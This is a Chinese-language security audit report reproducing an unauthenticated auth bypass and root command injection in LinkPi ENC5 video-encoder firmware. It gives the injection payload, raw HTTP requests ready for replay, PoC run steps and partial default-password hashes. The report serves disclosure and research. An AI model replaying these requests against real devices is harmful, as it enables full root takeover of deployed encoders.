# VULN-monitor-api-auth-bypass-rce —— LinkPi ENC5 20260930 `/link/monitor.php` Link\Api 分发器认证绕过 + `System::set_ntpd` 命令注入（root RCE）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC5（HI3531DV100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`）
- 发现来源：本轮自审（`/link/webflex` 未 include `session.php` 的端点清单）
- 漏洞组件：`/link/webflex/link/monitor.php` → `Link\App::run()`（`link/app.php`）→ `Link\Api\*`；
  认证逻辑 `Link\Api\Verify::link_verify()`（`link/api/verify.php`）；sink `Link\Api\System::set_ntpd()`
  （`link/api/system.php` 第 128–152 行）
- 根因：`link_verify()` 只在请求带 `verify=true`（HTTP Digest）或 `login=true`（会话 L/P/H 哈希）时才校验；
  两者都不带时函数直接返回，不抛异常。nginx 把正常的 UI 路由 `/link/<Class>/<func>` 重写为
  `monitor.php?class=..&func=..&verify=true&login=true`（`.htaccess`），因此正常路由是 401；
  直接请求 `/link/monitor.php?class=System&func=set_ntpd` 把 `verify/login` 参数省掉即绕过认证。
- 触发：未认证 `POST /link/monitor.php?class=System&func=set_ntpd`，JSON body
  `{"server":"127.0.0.1; id > /link/config/rce.txt; #","sync":true}`
  → `exec('/usr/sbin/ntpd -p '.$ntp['server'])`（`server` 来自 body，经 `ntp.json` 键白名单后拼接，无转义）
- 可观察现象：
  - 对照 1：未认证 `GET /dashboard.php` → 302 `/login.php`（`session.php` 门存在）
  - 对照 2：触发前 `GET /config/rce.txt` → 404
  - 对照 3：走正常门 `POST /link/System/set_ntpd`（带 verify/login）→ **401** `{"status":"error","msg":"认证失败"}`
  - 触发：`POST /link/monitor.php?class=System&func=set_ntpd` → **200** `{"status":"success","msg":"执行完成"}`
  - 读回：`GET /config/rce.txt`（nginx `/config/` 无认证 alias）→ **200** `uid=0(root) gid=0(root) groups=0(root),1001(audio)`
  - 来源：容器内 `/proc/net/tcp`（同一次注入读出）`ESTABLISHED` `050011AC:0050 0141A8C0:...` →
    本地 172.17.0.5:80 ← 对端 **192.168.65.1**（非回环）
- 证据：`evidence/VULN-monitor-api-auth-bypass-rce.pcap`（64 帧）、`poc/VULN-monitor-api-auth-bypass-rce.py`、本报告
- 估计严重度：CWE-306（关键功能缺失认证）+ CWE-78（OS 命令注入），CVSS 3.1
  `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8**（php-fpm `-R` 以 root 运行）

## 2. 前置条件与边界

- 需要的配置：无（出厂 `service.json` `php=true`、`nginx=true`）。
- 触发条件：访问 Web 端口 80；`monitor.php` 位于 web root，nginx `location ~\.php$` 可达。
- 同类面（同一根因，未单独当新条目）：
  - `Link\Api\System::set_sys_date()`：`exec("/link/bin/rtc -s time ".$time1." '".$time2."'")`，
    `$time1` 直接来自 `sysDate`，同样可注入（可经同一 `monitor.php` 绕过调用）。
  - 其余 `Link\Api\*` 方法（`set_network`、`mountDisk`、`Disk`/`Record`/`Stream` 等）都会因缺 `verify/login`
    参数而绕过 `link_verify()`——本条目只实测了 `set_ntpd` 的 root RCE。
  - `Link\Api\Local::*` 另有 `REMOTE_ADDR == 127.0.0.1` 限制（本实验室来源 192.168.65.1，会被拒，未绕过）。
- 不覆盖：`set_sys_date` 的实测、其他 `Link\Api` 方法的逐条影响评估、ENC1v2/ENC1v3、其他 build。

## 3. 复现环境

- 固件/镜像（本轮 ENC5 实测环境）：
  - 固件 zip sha256 `e6e85c9d25b34d9c07a8b958d239101d6195ae8f689abe4ceb257d446d473295`；
    `rootfs.img` sha256 `20f922bac6463bbb7c995a7cec4604d20a1b7d20ede59b808216fae198ea327f`
  - 镜像 `linkpi-enc5:20260930`，digest `sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`
  - `docker run -itdP` 只发布 80/tcp；nginx/1.22.1、PHP/8.0.28、php-fpm `-R`（root）
- 相关源码摘录（固件原始文件，未修改）：
  - `link/api/verify.php`：`if($_REQUEST['verify'] == 'true'){...}` / `if($_REQUEST['login'] == 'true' && $login){...}`
  - `link/app.php`：`$class_name='Link\Api\\'.ucfirst($_REQUEST['class']);` 反射调用 `$_REQUEST['func']`
  - `link/api/system.php`：`exec('/usr/sbin/ntpd -p '.$ntp['server']);`（`$ntp['server']` 可被 body 覆盖）
  - `.htaccess`：`location /link {rewrite ^(.*)/link/([a-zA-Z0-9_]+)/([a-zA-Z0-9_]+)$ ...monitor.php?class=$2&func=$3&verify=true&login=true}`

- ENC5 平台差异（与 ENCSH 20260930 逐文件对比，用于本次迁移核验）：
  - 芯片 **HI3531DV100**（`/link/config/hardware.json`：`fac=enc5`、`model=ENC5`；5 路 HDMI 编码器，
    `board.json` 的 `HDMI-A..HDMI-E` 5 个输入）。`/link/webflex` 全部 PHP（499 个文件）、
    `/link/shell/*` 脚本（23 个中 22 个；仅 `link/shell/init/chip.sh` 因芯片不同）、`/usr/nginx/conf/*`、
    `/usr/php/etc/*`、`usr/nginx/sbin/nginx`、`usr/php/sbin/php-fpm` 与 ENCSH 20260930
    **逐字节一致**（sha256 比对无差异）。
  - 二进制差异：`bin/busybox` 同为 BusyBox v1.20.2 但构建日期不同（ENC5 2017-11-24，ENCSH 2018-05-30）；
    `/link/bin/*` 的 vendor daemon（Encoder/NetManager/Logger/OLED/PortCtrl/avahi-daemon/
    dbus-daemon/mqtt/rtc/sls）与 `usr/lib/libLinkBase.so.1.0.0` 等库是 HI3531DV100 对应构建，
    sha256 与 ENCSH 不同；ENCSH 的 `/link/bin/Monitor` 在 ENC5 **不存在**（`app.sh` 的
    `mk_mon_monitor()` 也对 `3531DV100` 排除自动拉起），`/RPC6`→7020 默认无后端；
    ENC5 另带 `link/bin/PTZ`、`link/bin/dl_sdi_fw`（ENCSH 无）。
  - 文件差集：ENC5 新增 `link/config/audio/*`、`link/config/rpc.json`、`etc/openvpn/*`、
    `root/.ssh/*`、`ko/hi3531d_*.ko`、`ko/extdrv/*` 与 `/link/fac/{enc5,enc9,sdi,dsh,enc2}/*`；
    `/link/config` 下与硬件相关的 `board.json`/`hardware.json`/`gpio.json`/`group.json`/`config.json`/
    `videoBuffer.json`/`fac` 内容不同；`/link/config/passwd.json` 与 ENCSH 相同
    （`admin` md5 `21232f29...`、`superadmin` md5 `8136684e...`）。
  - ENC5 固件：`rootfs-enc5-20260930.zip`（75,119,340 字节，HTTP 200，Last-Modified 2026-10-10），
    zip sha256 `e6e85c9d25b34d9c07a8b958d239101d6195ae8f689abe4ceb257d446d473295`；`rootfs.img`（UBI，92,798,976 字节）sha256 `20f922bac6463bbb7c995a7cec4604d20a1b7d20ede59b808216fae198ea327f`；解包出 UBIFS 卷
    `1423782055/ubifs`（`ubireader_extract_files` + `tools/fix_perms.py` 还 inode 权限：
    dirs=311, files=1998, exec=872, links=1557）。
  - 镜像 `linkpi-enc5:20260930` digest `sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`；`docker run -itdP` 只发布 80/tcp。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc5_20260930 <image>
PORT=$(docker port linkpi_enc5_20260930 80/tcp | sed 's/.*://')
bash $KIT/scripts/repro-verify.sh poc/VULN-monitor-api-auth-bypass-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-monitor-api-auth-bypass-rce \
    --capture-port "$PORT" --iface lo0 --update-manifest
# 末行 REPRO_VERIFY: PASS
```

PoC 发出的 7 个请求（均带 `X-Repro-Nonce`）：

| # | 方法/路径 | 结果 |
|---|---|---|
| 1 | `GET /dashboard.php` | 302 `/login.php`（对照） |
| 2 | `GET /config/rce.txt` | 404（对照） |
| 3 | `POST /link/System/set_ntpd`（正常门） | 401 `认证失败`（对照） |
| 4 | `POST /link/monitor.php?class=System&func=set_ntpd` `{"server":"127.0.0.1; id > /link/config/rce.txt; #","sync":true}` | 200 `status=success` |
| 5 | `GET /config/rce.txt` | 200 `uid=0(root) gid=0(root) groups=0(root),1001(audio)` |
| 6 | `POST /link/monitor.php?class=System&func=set_ntpd`（server 写 `/proc/net/tcp`） | 200 |
| 7 | `GET /config/rce_src.txt` | 200，`ESTABLISHED` 行 `050011AC:0050 0141A8C0:... 01` |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：`GET /dashboard.php` → 302

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-890bbcbe991b07e9d17bb859
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=986a24d5aa6abebf4699d7197629f060; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /config/rce.txt` → 404

```http
GET /config/rce.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-890bbcbe991b07e9d17bb859
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：对照：正常受保护路由 `POST /link/System/set_ntpd` → 401（需要 Digest/会话）

```http
POST /link/System/set_ntpd HTTP/1.1
Accept-Encoding: identity
Content-Length: 30
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-890bbcbe991b07e9d17bb859
Connection: close

{"server": "x", "sync": false}
```

**关键响应**：

```http
HTTP/1.1 401 Unauthorized
Content-Type: application/json
Set-Cookie: PHPSESSID=ee857556c9e82f86cc1dd84a8a24582a; path=/

{
    "data": "",
    "status": "error",
    "msg": "认证失败"
}
```

### 第 4 步：触发：未认证 `POST /link/monitor.php?class=System&func=set_ntpd`，`server` 注入到 `exec()` → 200 `success`

```http
POST /link/monitor.php?class=System&func=set_ntpd HTTP/1.1
Accept-Encoding: identity
Content-Length: 67
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-890bbcbe991b07e9d17bb859
Connection: close

{"server": "127.0.0.1; id > /link/config/rce.txt; #", "sync": true}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=46d60c0017f9f0a4dabb1ebe99a242d2; path=/

{
    "data": "",
    "status": "success",
    "msg": "执行完成"
}
```

### 第 5 步：读回：`GET /config/rce.txt` → `uid=0(root)`

```http
GET /config/rce.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-890bbcbe991b07e9d17bb859
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root),1001(audio)
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-monitor-api-auth-bypass-rce.pcap`
- 帧数：**64**；sha256：`0ae122a8d395ccb55a175fdd804a99c32dff83830a9cf2f3bc63619254391123`
- 本次运行 nonce：`RV-890bbcbe991b07e9d17bb859`（`MANIFEST.json` 同名；PCAP 原始字节含该 `X-Repro-Nonce` 共 **5** 处，证明抓包来自本次 PoC 运行）
- 抓包参数：iface `lo0`，过滤 `tcp port 57354`（宿主发布端口）；时间窗 2026-12-20T02:14:50Z – 2026-12-20T02:14:50Z；状态目录 `~/.cache/vuln-repro-capture/`；`evidence/MAP.tsv` 已登记
- HTTP 请求/响应帧序列（tshark 复核：5 个 HTTP 请求、5 个 HTTP 响应）：
  - 帧 5 `GET /dashboard.php` → 帧 7 (**302**)
  - 帧 17 `GET /config/rce.txt` → 帧 19 (**404**)
  - 帧 30 `POST /link/System/set_ntpd` → 帧 33 (**401**)
  - 帧 44 `POST /link/monitor.php?class=System&func=set_ntpd` → 帧 47 (**200**)
  - 帧 57 `GET /config/rce.txt` → 帧 59 (**200**)

### 5.2 关键响应（本次抓包）

- 帧 7（stream 0）→ HTTP **302**（空 body）
- 帧 19（stream 1）→ HTTP **404**，body: `<html> <head><title>404 Not Found</title></head> <body> <center><h1>404 Not Found</h1></center> <hr><center>nginx/1.22.1</center> </body> </html>`
- 帧 33（stream 2）→ HTTP **401**，body: `{ "data": "", "status": "error", "msg": "认证失败" }`
- 帧 47（stream 3）→ HTTP **200**，body: `{ "data": "", "status": "success", "msg": "执行完成" }`
- 帧 59（stream 4）→ HTTP **200**，body: `uid=0(root) gid=0(root) groups=0(root),1001(audio)`

### 5.3 判定

- `repro-verify.sh` 动态验证结论：**PASS**（PoC 末行协议行与退出码 0 一致；PCAP 含本次 nonce）。
- PoC 协议行：`REPRO_VERDICT: PASS GET /config/rce.txt -> 'uid=0(root) gid=0(root) groups=0(root),1001(audio)'; container-side source 192.168.65.1`
- 判定依据与对照见 §1、§6；本次运行 full PoC 输出见抓包对应请求（`关键步骤 HTTP 报文` 节）。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 1 | `GET /dashboard.php` 无会话 | 302 `/login.php` | 302 |
| 对照 2 | `GET /config/rce.txt` 触发前 | 404 | 404 |
| 对照 3 | `POST /link/System/set_ntpd`（verify/login 门） | 401 | 401 `认证失败` |
| 触发 | 直连 `monitor.php` 省略 verify/login | 200 `success` 且注入执行 | 200 `success`，读回 root id |
| 读回 | `GET /config/rce.txt` | 200 含 `uid=0(root)` | 200 `uid=0(root) gid=0(root) groups=0(root),1001(audio)` |
| 来源 | 容器 `/proc/net/tcp` | `ESTABLISHED` 对端非回环 | 192.168.65.1（本地 172.17.0.5:80） |

## 7. 没测 / 未成功的部分（如实边界）

- 未测 `set_sys_date` 注入（同根因）、`Link\Api\Local::*` 的 localhost 限制能否被绕过（未尝试）。
- 未逐个评估 `Link\Api` 其余方法在绕过认证后的影响（只证明 `set_ntpd` root RCE）。
- 未在真机（192.168.88.88）上跑；实验室容器与真机差异见本报告 §3。
- 宿主 pcap 两端为 127.0.0.1（Docker Desktop 端口转发），容器侧来源由 `/proc/net/tcp` 读回证明。
- 该漏洞是本轮审计发现，与已交付的 CVE-2026-155911/155912 不同端点、不同根因，未提交 CVE 编号。

## 8. 参考

- 固件 `/link/webflex/link/monitor.php`、`link/app.php`、`link/api/verify.php`、`link/api/system.php`、
  `/link/webflex/.htaccess`（20260930 rootfs 原始文件）
